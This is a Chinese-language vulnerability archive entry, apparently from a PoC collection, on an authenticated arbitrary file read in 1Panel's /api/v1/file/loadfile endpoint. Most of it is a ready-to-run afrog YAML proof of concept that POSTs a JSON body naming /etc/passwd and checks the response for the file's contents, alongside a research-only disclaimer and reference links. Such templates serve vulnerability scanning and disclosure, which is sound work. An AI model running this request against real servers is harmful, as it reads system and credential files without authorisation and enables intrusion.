---
title: '1panel-loadfile-fileread: 1Panel loadfile 后台文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: fit2cloud
product: 1Panel
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/1panel-loadfile-fileread.yaml
biupoc_url: https://poc.biu.life/ti/wh2MjRwxvlL_1ZJ02G03gDpFc4WQlWprEx8Mwvg1FCHIRUEA55v7iYq92pRxbXt-4cbRrI3CmizOxFZ1eBdZYRrv3ihWEePu2xtyzyNFBh7c
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/1Panel-loadfile-%E5%90%8E%E5%8F%B0%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/passwa11/2023Hvv_/blob/main/1Panel%20loadfile%20%E5%90%8E%E5%8F%B0%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/2791.html
- https://github.com/0day404/HV-2024-POC/blob/main/Panel%20loadfile%20%E5%90%8E%E5%8F%B0%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://avd.aliyun.com/detail?id=AVD-2023-39964
- https://github.com/SleepingBag945/dddd/releases
---

# 1panel-loadfile-fileread: 1Panel loadfile 后台文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wh2MjRwxvlL_1ZJ02G03gDpFc4WQlWprEx8Mwvg1FCHIRUEA55v7iYq92pRxbXt-4cbRrI3CmizOxFZ1eBdZYRrv3ihWEePu2xtyzyNFBh7c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：1Panel
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

1Panel后台存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器中的敏感信息文件

## PoC

```yaml
id: 1panel-loadfile-fileread

info:
  name: 1Panel loadfile 后台文件读取漏洞
  author: peiqi
  severity: high
  verified: true
  description: |-
    1Panel后台存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器中的敏感信息文件
  tags: 1panel,fileread
  created: 2023/08/15

rules:
  r0:
    request:
      method: POST
      path: /api/v1/file/loadfile
      headers:
        Content-Type: application/json; charset=utf-8
      body: |
        {"paht":"/etc/passwd"}
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_1panel-loadfile-fileread-1panel-loadfile-后台文件读取漏洞.yaml`](../../pocs/2025/2025_1panel-loadfile-fileread-1panel-loadfile-后台文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/1panel-loadfile-fileread.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/1Panel-loadfile-%E5%90%8E%E5%8F%B0%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/passwa11/2023Hvv_/blob/main/1Panel%20loadfile%20%E5%90%8E%E5%8F%B0%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/2791.html
- https://github.com/0day404/HV-2024-POC/blob/main/Panel%20loadfile%20%E5%90%8E%E5%8F%B0%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://avd.aliyun.com/detail?id=AVD-2023-39964
- https://github.com/SleepingBag945/dddd/releases
